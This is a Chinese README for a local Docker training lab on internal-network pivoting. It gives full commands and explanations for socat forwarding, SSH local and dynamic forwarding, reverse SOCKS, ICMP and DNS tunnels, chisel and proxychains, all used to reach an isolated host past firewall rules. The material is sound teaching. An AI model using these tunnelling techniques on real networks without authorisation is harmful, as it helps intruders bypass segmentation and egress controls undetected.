# 内网隧道靶场（tunnel-lab）

三机双网，攻击机和内网机物理隔离，必须自己搭隧道才能拿到 flag。
覆盖网络层 / 传输层 / 应用层，既有 stdlib 手写实现，也有 chisel / iodine /
proxychains / frp 等真实工具。八个 flag，冷启动自检全绿。

## 分层练习矩阵

按 OSI 层组织，每层都有对应关卡。建议从上往下打，体会"越往上越像正常流量、越难查"。

- 网络层（L3）
  - L5 ICMP 隧道：把 HTTP 请求塞进 ICMP echo，只放行 ping 时用。stdlib 手写。
  - 说明：GRE / WireGuard 这类需要 tun 转帧的 L3 隧道，在 macOS Docker
    Desktop 内核里建得起接口但转不了帧（实测 `Invalid argument`），所以没做成关卡。
- 传输层（L4）
  - L1 socat 端口转发：最纯粹的字节搬运，stdlib 之外的经典小工具。
  - L6 chisel 反向隧道：真实 Go 二进制，反向 SOCKS，绕过入站封锁。
- 应用层（L7）
  - L2 SSH `-L` / `-D`：加密 + 认证，`-D` 是通用 SOCKS。
  - L3 反向 SOCKS：stdlib 手写，控制通道 + 数据通道分离。
  - L4 HTTP 代理：stdlib 手写，绝对 URI 的 GET + CONNECT。
  - L7 DNS 隧道：把请求编码成 DNS TXT 查询，只放行 UDP 53 时用。stdlib 手写。
- 工具链
  - L8 proxychains：链式代理，把前面的 SOCKS 串成多级跳。
  - frp：真实内网穿透工具，二进制已放进镜像，可在 pivot 起 frps、attacker 起 frpc 自行练习。

## 网络拓扑

```
front-net (10.88.1.0/24)
  attacker  ──────────  pivot
                          │ 双网卡
back-net  (10.88.2.0/24)  │
                        internal:8000  ← 四个 flag
```

attacker 不在 back-net，`curl http://internal:8000` 必定失败。
pivot 模拟"已拿到 shell 的边界机"，是唯一能同时看到两侧的跳板。

## 核心原理

### 一句话本质

隧道就是**一个中间人进程**：它同时跟两边各建一条 TCP 连接，然后做一件极简的事——

```python
def pipe(a, b):
    def copy(src, dst):
        while True:
            data = src.recv(65536)   # 从一头读
            if not data:
                break
            dst.sendall(data)        # 原样写给另一头
    t = threading.Thread(target=copy, args=(a, b)).start()
    copy(b, a)                       # 反方向再来一遍
    t.join()
```

这段代码在靶场里出现了**三次**：`rev_agent.py`、`rev_server.py`、`http_proxy.py`
（ICMP / DNS 版是同构的简化重写）。看懂它，所有隧道的骨架就都懂了。

中间人不解析 HTTP、不关心 flag 是什么，它只搬字节。
SSH、SOCKS、HTTP 代理的差异**不在于怎么搬字节**，而在于两件事：

1. 中间人**怎么知道该连谁**（目标地址从哪来）
2. 这条通道**怎么建立**（谁主动连谁、跑在什么协议上）

### 各关的差别：目标地址从哪来

- **L1 socat**：写死在命令行 `TCP:internal:8000`。启动后只搬这一对，改目标要重启。
- **L2 `ssh -L`**：写在 ssh 参数里 `-L 18080:internal:8000`，固定一个目标。
- **L2 `ssh -D`**：不写目标。客户端按 SOCKS5 协议把目标地址发过来，代理现连。
- **L3 反向 SOCKS**：通过 9001 控制通道现发 `CONNECT sid host port`。
  `sid` 是关键——多个会话共用一条控制通道，靠它把回程数据对准正确的连接。
- **L4 HTTP 代理**：从 HTTP 请求行里解析。绝对 URI 的 `GET http://host:port/path`
  或 `CONNECT host:port`，再过一遍 ACL 白名单。
- **L5 ICMP**：本地 HTTP 代理把目标编码进 ICMP echo 的 payload。
- **L6 chisel**：客户端在连接时声明 `R:1082:socks`，服务端据此开反向 SOCKS。
- **L7 DNS**：目标编码进 TXT 查询的子域名 `get.host.port.path.t.lab`。

### 正向与反向：谁主动连谁

这是比"用哪个工具"更重要的问题，由防火墙方向决定：

- **正向**：攻击机主动连边界机的监听端口。
  要求边界机入站可达——DMZ、有端口映射时可行。
- **反向**：边界机主动外连攻击机。
  只要边界机能出网就行——出站策略通常比入站宽松得多，所以实战更常见。

L2 是正向（attacker `ssh` 连 pivot 的 22）。
L3 是反向（pivot 的 `rev_agent.py` 主动连 attacker 的 9001），
所以它能绕过"边界机入站全封"的场景。

### 为什么必须搭隧道：隔离是怎么生效的

Docker bridge 网络本质是 Linux network namespace + 网桥。
只有加入同一个网络的容器，才有通往那个网桥的网卡和路由。

- attacker 只有 `eth0`（10.88.1.x），没有 back-net 的网卡，
  `internal` 这个名字对它**连 DNS 都解析不出来**——不是"连不上"，是"不知道是谁"。
- pivot 有 `eth0` + `eth1` 两张网卡，同时认识两个网络，所以能当跳板。

验证：进 attacker 跑 `getent hosts internal`，会一无所获；进 pivot 跑同样的命令能看到 10.88.2.x。

### 分层与代价

越往应用层走，流量越像正常业务，越难被边界设备识别；代价是开销和复杂度。

- **传输层（L1）**：纯字节搬运，最快，但端口和流量特征明显。
- **SSH（L2）**：加密 + 认证，`-D` 提供通用 SOCKS，功能最全，需要账号。
- **应用层（L3/L4）**：混在 HTTP 流量里，只开 80/443 的环境也能通，
  但要处理协议细节（SOCKS 握手、绝对 URI、CONNECT），代码复杂得多。

## 快速开始

在 `tunnel-lab/` 目录下：

```sh
docker compose up -d --build     # 启动
./scripts/check.sh               # 八关自检（含直连失败验证）
docker compose down              # 关闭
```

自检输出十个 `[PASS]`：直连不通 + L1 + L2 两种 + L3 + L4 + L5 + L6 + L7 + L8。

进入某台机器操作：

```sh
docker exec -it tunnel-attacker sh    # 攻击机（你在这边）
docker exec -it tunnel-pivot sh       # 边界机（假设已拿下 shell）
docker exec -it tunnel-internal sh    # 内网机（看答案用）
```

## 八关练习

前置：确认直连不通（这关不打通任何隧道）：

```sh
docker exec tunnel-attacker wget -q -O - --timeout=2 http://internal:8000/health
# 无输出 / 超时 —— 正确
```

### L1 socat 端口转发（传输层）

思路：在能摸到内网的 pivot 上监听一个端口，把流量转发到 internal:8000。

```sh
# 在 pivot 上
docker exec tunnel-pivot socat TCP-LISTEN:8888,fork TCP:internal:8000 &
# 在 attacker 上读 flag
docker exec tunnel-attacker wget -q -O - http://pivot:8888/flag/l1
```

对应 flag 文件：`flags/l1.flag`。

发生了什么：`socat` 在 pivot 的 8888 端口 accept 一条连接，
同时自己连向 `internal:8000`，然后在两条连接间双向 `recv/send`。
attacker 以为自己在访问 `pivot:8888`，实际读到的是 internal 的响应——
这就是最纯粹的"中间人"，没有任何协议解析。

### L2 SSH 隧道（本地转发 + 动态转发）

pivot 的 sshd 已配好免密登录（attacker 容器里有私钥）。

本地转发 `-L`：把内网的 8000 搬到 attacker 本地的 18080。

```sh
docker exec tunnel-attacker sh -c \
  'ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
   -i /root/.ssh/id_ed25519 -N -L 18080:internal:8000 root@pivot &'
docker exec tunnel-attacker wget -q -O - http://127.0.0.1:18080/flag/l2
```

动态转发 `-D`：在 attacker 本地开 SOCKS 代理，所有流量经 pivot 转发。

```sh
docker exec tunnel-attacker sh -c \
  'ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
   -i /root/.ssh/id_ed25519 -N -D 1081 root@pivot &'
docker exec tunnel-attacker \
  curl -s --socks5-hostname 127.0.0.1:1081 http://internal:8000/flag/l2
```

`-L` 是"一个端口对一个目标"，`-D` 是"整个 SOCKS 代理"——后者才是内网漫游的主力。

发生了什么：`ssh` 在 attacker 本地监听，把收到的字节通过**已加密的 SSH 连接**
送到 pivot 上的 sshd，由 sshd 代表 attacker 去连 `internal:8000`。

- `-L 18080:internal:8000`：本地 18080 ↔ 固定目标 internal:8000，一个端口一个用途。
- `-D 1081`：本地 1081 变成 SOCKS5 代理。curl 先用 SOCKS 握手告诉它"我要连
  internal:8000"，ssh 才知道往哪转发。`--socks5-hostname` 表示域名交给代理去解析
  （域名解析也必须走代理，否则本地解析不出 internal）。

### L3 反向 SOCKS（绕过入站封锁）

常规 SOCKS 要攻击机连边界机的端口；如果边界机入站被封，就得反过来：
让边界机主动连攻击机。

- attacker 上的 `rev_server.py`：9001 控制端口、9002 数据端口、1080 本地 SOCKS
- pivot 上的 `rev_agent.py`：主动连 attacker:9001，收到目标后从自己这边连内网

两个进程随容器自动启动，直接用即可：

```sh
docker exec tunnel-attacker \
  curl -s --socks5-hostname 127.0.0.1:1080 http://internal:8000/flag/l3
```

想看隧道建立过程：

```sh
docker logs tunnel-attacker    # 看 CONNECT sid host port
docker logs tunnel-pivot       # 看 agent connected / established
```

发生了什么（四步）：

1. pivot 的 agent **主动外连** attacker:9001，建立长期控制通道。
2. curl 连 attacker 本地 1080 发 SOCKS 请求：`CONNECT internal:8000`。
3. server 生成一个 `sid`，通过控制通道发 `CONNECT <sid> internal 8000`。
4. agent 在**自己这一侧**连 internal，再新建一条到 attacker:9002 的数据连接，
   首行写 `sid`，然后把两条连接 `pipe()` 起来。

为什么要分 9001/9002 两条通道：控制通道只传短指令，长期复用；
每个会话的数据走独立连接，靠 `sid` 对应。这样多个 curl 请求不会串线。
这里正是前面那条 `pipe()` 函数出现的地方——控制逻辑再复杂，
最后搬字节的还是那个循环。

### L4 HTTP 代理隧道（应用层）

pivot 的 8080 上跑了一个标准 HTTP 正向代理，带 ACL 只放行 `internal:8000`。
curl 用 `-x` 指定代理：

```sh
docker exec tunnel-attacker \
  curl -s -x http://pivot:8080 http://internal:8000/flag/l4
```

注意这里走的是**绝对 URI 的 GET**，不是 CONNECT。
curl 只有访问 `https://` 目标时才用 CONNECT；对 `http://` 目标会直接发
`GET http://internal:8000/... HTTP/1.1`，所以代理必须同时支持两种形式。

发生了什么：代理读懂 HTTP 请求行，从里面取出 `host:port`，
过一遍 ACL（只放行 `internal:8000`），然后连目标、改写请求、把原始响应透传回来。
跟 L1/L2/L3 最大的区别是：**这一关的中间人能看懂应用层协议**。
它能做 ACL、能记日志、能改请求——隐蔽性更好，但也更重、更容易被识别成代理。

对比一下四种"连谁"的方式，如果只记一句话：
L1 写死在命令里，L2 写在 ssh 参数里，L3 走控制通道现发，L4 从 HTTP 请求里解析。

### L5 ICMP 隧道（网络层）

只放行 ping、不放行 TCP 的环境用这招。attacker 上 18083 是本地 HTTP 代理，
它把请求塞进 ICMP echo 发给 pivot；pivot 的 raw socket 收到后取回内容，
分块塞进 echo reply。全程没有一个 TCP 连接穿过边界。

```sh
docker exec tunnel-attacker \
  curl -s -x http://127.0.0.1:18083 http://internal:8000/flag/l5
```

两个服务端随容器启动（需要 `NET_RAW` 能力）。看日志：

```sh
docker logs tunnel-attacker | grep icmp
docker logs tunnel-pivot    | grep icmp
```

### L6 chisel 反向隧道（真实工具）

chisel 是 Go 写的单文件隧道工具。这里演示反向 SOCKS：
attacker 起 server，pivot 主动连过来，在 attacker 本地开 SOCKS。

```sh
# attacker：服务端，-R 允许反向端口，-S 开 socks5
docker exec -d tunnel-attacker \
  chisel server --port 8979 --reverse --socks5 --auth user:pass
# pivot：客户端主动外连，R:1082:socks 表示在服务端开 1082 的 socks
docker exec -d tunnel-pivot \
  chisel client --auth user:pass attacker:8979 R:1082:socks
# attacker 用这个 socks 取 flag
docker exec tunnel-attacker \
  curl -s --socks5-hostname 127.0.0.1:1082 http://internal:8000/flag/l6
```

跟 L3 的自写反向 SOCKS 对比：功能一样，但 chisel 自带加密、认证、多路复用，
这就是"真实工具"和"教学版"的差别。

### L7 DNS 隧道（应用层，仅 UDP）

只放行 DNS（UDP 53）时，把数据编码进域名。attacker 上 18081 是本地代理，
把 `GET /flag/l7` 变成 `get.internal.8000.flag-l7.t.lab` 这样的 TXT 查询；
pivot 上的假权威 DNS 解析出目标、取回内容、base32 编码后放进 TXT 记录。

```sh
docker exec tunnel-attacker \
  curl -s -x http://127.0.0.1:18081 http://internal:8000/flag/l7
```

这里用 stdlib 手写而不是 iodine，是因为 iodine 靠 tun 接口转 IP 包，
而当前 Docker Desktop 内核不允许 tun 转帧（见下方认知纠错第 6 条）。
真机上 iodine 功能更完整，二进制已放进镜像可自行尝试。

### L8 proxychains 链式代理（工具链）

前面搭的 SOCKS 都是"单跳"。proxychains 把这些跳串成链，
让任意程序（curl、nmap、ssh）无感知地走代理。

```sh
docker exec tunnel-attacker sh -c '
  mkdir -p /etc/proxychains
  cp /opt/proxychains.conf /etc/proxychains/proxychains.conf
  proxychains4 -q curl -s http://10.88.2.2:8000/flag/l8
'
```

配置里 `socks5 127.0.0.1 1080` 指向 L3 的反向 SOCKS。再加一行
`socks5 ... 1081` 就能串两级（第一跳要能连到第二跳，真实多级代理就是这个约束）。
注意这里没开 `proxy_dns`：它会劫持 DNS 解析，把 Docker 内部主机名
`internal` 也丢给代理，反而解析不出来。真实场景要隐藏 DNS 查询时才开。

## 认知纠错（搭建过程中踩的坑）

记录几个真实报错和原因，方便回头查：

**1. Docker 地址池耗尽**
第一次 `docker compose up` 报 `all predefined address pools have been fully subnetted`。
原因是宿主上已经跑了十几个靶场网络，Docker 默认的 172.17–172.31 和
192.168.0.0/16 都分完了。后来试着指定 `172.20.1.0/24`，又报
`invalid pool request: Pool overlaps`——因为 172.20 落在默认池范围内，
即使当前没被占用也算重叠。最终用默认池外的 `10.88.0.0/16` 切两个 /24 解决。

**2. 反向 agent 三次超时**
`rev_agent.py` 里 `create_connection(timeout=3)` 连上后没清超时，
控制通道空闲 3 秒就被 `recv` 抛 `TimeoutError`，agent 直接退出。
修复：连上后 `ctrl.settimeout(None)`。

**3. `pkill -f` 把自己杀了**
自检脚本里写 `pkill -f "socat TCP-LISTEN:8888"`，结果把执行它的
`sh -c` 也匹配上了（命令行里包含这串文本），shell 自杀，后面的启动命令
根本没执行。改成 `pkill -x socat` 按进程名精确匹配。

**4. SSH host key 变化**
pivot 每次重建都会 `ssh-keygen -A` 生成新主机密钥，attacker 的
`known_hosts` 里留着旧记录，导致 `WARNING: REMOTE HOST IDENTIFICATION
HAS CHANGED`，并且**端口转发被直接禁用**（不只是警告）。
修复：加 `-o UserKnownHostsFile=/dev/null`，靶场环境本来就不该信任固定主机密钥。

**5. HTTP 代理只实现 CONNECT 不够**
第一版只写了 `do_CONNECT`，curl 访问 http 目标返回 405。
补上 `do_GET` 处理绝对 URI 后才通——这也是"以为懂了 HTTP 代理，
其实漏了最常用那条路径"的典型。

**6. GRE / WireGuard 隧道接口建得起但转不了帧**
在 macOS Docker Desktop 里 `ip tunnel add mode gre` 和 `ip link add type wireguard`
都成功，接口也有 IP，但 `ping` 对端一律 `Invalid argument`。
这是宿主 VM 内核对隧道接口转发的限制，不是配置问题。
结论：网络层改做 ICMP 隧道（raw socket，不依赖 tun），已实测 payload 完整送达。

**7. DNS 响应头字段数写错**
构造 DNS 响应时 `struct.pack("!HHHHHH", 0x8180, 1, 1, 0, 0)` 少给了一个值
（6 个 H 却只传 5 个），报 `struct.error`。DNS 头是 id + 5 个 16 位字段，
id 已单独前置，所以应该用 `!HHHHH`。

**8. TXT rdata 多包了一层长度**
把 TXT 字符串序列又用 `struct.pack("!H", len(txt))` 包了一层，
但总长度已经写在 answer RR 的 rdlength 字段里，客户端因此解出
`\x00\x29` 这种非 base32 字符。去掉多余的一层才通。

**9. 端口冲突：ICMP 客户端和 ssh -L 抢 18080**
ICMP 本地代理最初也用 18080，和 L2 的 `ssh -L 18080` 撞车。
表现是 L2 报 `bind: Address in use`，访问 18080 却拿到 ICMP 代理的
`400 absolute URI required`。改成 ICMP 用 18083。

**10. 反向 agent 断线不重连**
第一版 agent 只在启动时连一次 attacker:9001。attacker 容器一重建，
控制通道就断，agent 永远失联，L3/L8 全废。
改成 `while True` 里连接 + `control_loop` + 断开后 sleep 重连。
踩这个坑时还写错过一次：`try` 里 `break` 导致连上后直接跳出循环，
control_loop 从不执行——`break` 必须去掉，靠 `continue` 处理失败分支。

**11. proxychains 的 DNS 劫持与主机名**
开 `proxy_dns` 后，Docker 内部主机名 `internal` 解析失败（`Could not resolve host`），
因为解析也被丢给 SOCKS 代理了。靶场里关掉它，用 internal 的 IP 直连。
另外自检脚本里不能从 pivot 的 eth0 取 internal 的地址——那是 pivot 自己。

## 目录结构

```
tunnel-lab/
├── compose.yml          # 三机双网编排（显式网段）
├── flags/               # 四个 flag
├── attacker/
│   ├── Dockerfile          # ssh client / socat / curl / iodine / proxychains
│   ├── id_ed25519          # 免密私钥
│   ├── rev_server.py       # L3 控制端 + 本地 SOCKS5
│   ├── icmp_client.py      # L5 本地 HTTP 代理 -> ICMP
│   ├── dns_client.py       # L7 本地 HTTP 代理 -> DNS TXT
│   ├── proxychains.conf    # L8 链式代理配置模板
│   └── bin/                # chisel / frpc（arm64 二进制）
├── pivot/
│   ├── Dockerfile          # sshd / socat / iodine / iproute2
│   ├── entrypoint.sh       # 拉起 sshd + 四个服务
│   ├── rev_agent.py        # L3 反向 agent（带断线重连）
│   ├── http_proxy.py       # L4 正向代理（GET + CONNECT）
│   ├── icmp_server.py      # L5 ICMP 服务端
│   ├── dns_server.py       # L7 假权威 DNS
│   └── bin/                # chisel / frpc / frps
├── internal/
│   ├── Dockerfile
│   └── server.py           # 八个 flag 的 HTTP 服务
└── scripts/check.sh        # 一键自检（十项）
```

## 安全声明

只在本地 Docker 环境练习，端口未映射到宿主外部网络（0.0.0.0）。
所有 flag 均为教学占位符，无真实敏感数据。
